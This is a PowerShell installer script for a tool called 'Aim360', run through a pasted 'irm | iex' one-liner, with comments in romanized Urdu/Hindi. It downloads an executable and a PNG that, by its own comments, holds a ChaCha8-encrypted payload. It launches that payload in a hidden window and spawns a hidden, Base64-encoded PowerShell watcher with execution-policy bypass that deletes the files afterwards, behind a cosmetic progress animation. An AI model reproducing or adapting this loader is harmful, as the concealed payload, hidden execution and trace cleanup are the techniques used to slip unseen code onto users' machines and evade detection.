# ---------------------------------------------------------------------------
#  Aim360 - installer / launcher
#
#  Usage:
#      irm https://raw.githubusercontent.com/saraza0054-00/aim360-script/main/run.ps1 | iex
#
#  UI: header type hota hai, phir checklist - fetching / installing / loading
#  image / clearing. Har step ke aage dots ("...") chalti rehti hain jab tak
#  uska kaam khatam na ho, phir wahi line green [+] ban jati hai. Window khud
#  band nahi hoti.
#
#  Sirf do files download hoti hain - Launcher.exe + image.png (payload usi ke
#  andar ChaCha8-encrypted hai). Staging folder %TEMP%\<guid>\, decrypted copy
#  %TEMP%\<random>.png. Do hidden watchers baad me safai karte hain.
# ---------------------------------------------------------------------------

$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

$repo = "saraza0054-00/aim360-exe"
$base = "https://raw.githubusercontent.com/$repo/main"

# PS 5.1 ka default TLS 1.0/1.1 hota hai - GitHub raw us par handshake ke waqt
# latak jata hai. Yahi wajah thi ke "Fetching files" wahi ruka rehta tha.
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
} catch { }

try { $Host.UI.RawUI.WindowTitle = "Aim360" } catch { }

$frames = @("   ", ".  ", ".. ", "...")     # dots animation ke 4 frame

# ── text helpers ────────────────────────────────────────────────────────────
# Typewriter: har character thoda ruk kar chhapta hai.
function Write-Type([string]$Text, [int]$Delay = 22, [string]$Color = "Gray", [int]$Indent = 4)
{
    Write-Host (" " * $Indent) -NoNewline
    foreach ($ch in $Text.ToCharArray()) {
        Write-Host $ch -NoNewline -ForegroundColor $Color
        Start-Sleep -Milliseconds $Delay
    }
    Write-Host ""
}

# Busy line: "[ ] Label  ..." - dots badalti rehti hain, koi spinner nahi.
function Show-Busy([string]$Label, [int]$i)
{
    Write-Host ("`r   [ ] " + $Label.PadRight(24)) -NoNewline -ForegroundColor DarkGray
    Write-Host $frames[$i % 4] -NoNewline -ForegroundColor Cyan
}

function Show-Done([string]$Label)
{
    Write-Host ("`r   [+] " + $Label.PadRight(24) + "   ") -ForegroundColor Green
}

# ── step runners ────────────────────────────────────────────────────────────
# Download: async WebClient (2 files parallel) + dots animation. Koi blocking
# Invoke-WebRequest nahi, is liye line hamesha hilta rehta hai - dead nahi lagta.
function Step-Download([string]$Label, [string[]]$Urls, [string[]]$Dests, [int]$MinMs = 600)
{
    # Har file ka apna WebClient - ek client do concurrent download nahi kar sakta.
    $clients = @()
    $tasks   = @()
    for ($k = 0; $k -lt $Urls.Count; $k++) {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0")
        $clients += $wc
        $tasks   += $wc.DownloadFileTaskAsync((New-Object System.Uri $Urls[$k]), $Dests[$k])
    }

    $sw = [Diagnostics.Stopwatch]::StartNew()
    $i  = 0
    $failed = $null

    while ($true) {
        $busy = $false
        foreach ($t in $tasks) {
            if (-not $t.IsCompleted) { $busy = $true }
            elseif ($t.IsFaulted -and -not $failed) {
                $failed = $t.Exception.GetBaseException().Message
            }
        }
        if (-not $busy -and $sw.ElapsedMilliseconds -ge $MinMs) { break }
        if ($sw.ElapsedMilliseconds -gt 90000) {
            foreach ($c in $clients) { try { $c.CancelAsync() } catch { } }
            $failed = "network timeout"
            break
        }
        Show-Busy $Label $i
        Start-Sleep -Milliseconds 110
        $i++
    }
    foreach ($c in $clients) { try { $c.Dispose() } catch { } }

    # Fallback: proxy / purana TLS - seedha Invoke-WebRequest se dobara try.
    if ($failed) {
        for ($k = 0; $k -lt $Urls.Count; $k++) {
            Invoke-WebRequest $Urls[$k] -OutFile $Dests[$k] -UseBasicParsing -TimeoutSec 60
        }
    }
    Show-Done $Label
}

# Local kaam (folder check, env var, spawn) - kaam turant hota hai, animation
# minimum time tak chalti rehti hai taaki aankh ko dikhe.
function Step-Work([string]$Label, [scriptblock]$Work, [int]$MinMs = 800)
{
    $sw = [Diagnostics.Stopwatch]::StartNew()
    & $Work
    $i = 0
    while ($sw.ElapsedMilliseconds -lt $MinMs) {
        Show-Busy $Label $i
        Start-Sleep -Milliseconds 110
        $i++
    }
    Show-Done $Label
}

# ── header ──────────────────────────────────────────────────────────────────
try { Clear-Host } catch { }
Write-Host ""
Write-Type "A I M 3 6 0" 26 "Cyan"
Write-Host "    ------------------------" -ForegroundColor DarkGray
Write-Host ""

$guid = [System.Guid]::NewGuid().ToString("N")
$dir  = Join-Path $env:TEMP $guid
$ldr  = Join-Path $dir "Launcher.exe"
$img  = Join-Path $dir "image.png"

try {
    New-Item -ItemType Directory -Path $dir -Force | Out-Null

    # 1. Dono files: Launcher.exe + image.png
    Step-Download "Fetching files" `
        @("$base/Launcher.exe", "$base/image.png") `
        @($ldr, $img) 700

    # 2. Size check + AIM_GUID_DIR
    Step-Work "Installing" {
        $size = (Get-Item -LiteralPath $img -ErrorAction Stop).Length
        if ($size -lt 1048576) { throw "package incomplete" }
        $env:AIM_GUID_DIR = $dir + "\"
    } 900

    # 3. Launcher chalao (image decrypt karke %TEMP%\<random>.png banata hai)
    $proc = $null
    Step-Work "Loading image" {
        $script:proc = Start-Process -FilePath $ldr -WorkingDirectory $dir -WindowStyle Hidden -PassThru
    } 850

    # 4. Hidden watcher chhodo: launcher exit hote hi uska folder, app exit hote
    #    hi %TEMP% ka .png copy. (Running exe / mapped image khud ko delete nahi
    #    kar sakte, is liye watcher zaroori hai.)
    Step-Work "Clearing" {
        $watch = @"
`$d = '$dir'
`$id = $($proc.Id)
`$i = 0
while (`$i -lt 600 -and `$id -and (Get-Process -Id `$id -ErrorAction SilentlyContinue)) {
    Start-Sleep -Milliseconds 200; `$i++
}
for (`$i = 0; `$i -lt 3600; `$i++) {
    if (-not (Test-Path -LiteralPath `$d)) { break }
    try { Remove-Item -LiteralPath `$d -Recurse -Force -ErrorAction Stop; break } catch { }
    Start-Sleep -Milliseconds 400
}
"@
        $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watch))
        Start-Process -FilePath "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                      -ArgumentList "-NoProfile", "-ExecutionPolicy", "Bypass", `
                                    "-WindowStyle", "Hidden", "-NonInteractive", `
                                    "-EncodedCommand", $enc `
                      -WorkingDirectory $env:TEMP `
                      -WindowStyle Hidden
    } 750

    Write-Host ""
    Write-Type "Aim360 is running." 24 "White"
    Write-Type "You can close this window." 12 "DarkGray"
    Write-Host ""
}
catch {
    Write-Host ("`r   [!] Stopped" + (" " * 26)) -NoNewline -ForegroundColor Red
    Write-Host ""
    Write-Host ""
    Write-Type "Something went wrong. Check your connection" 12 "DarkGray"
    Write-Type "and run the command again." 12 "DarkGray"
    Write-Host ""
}
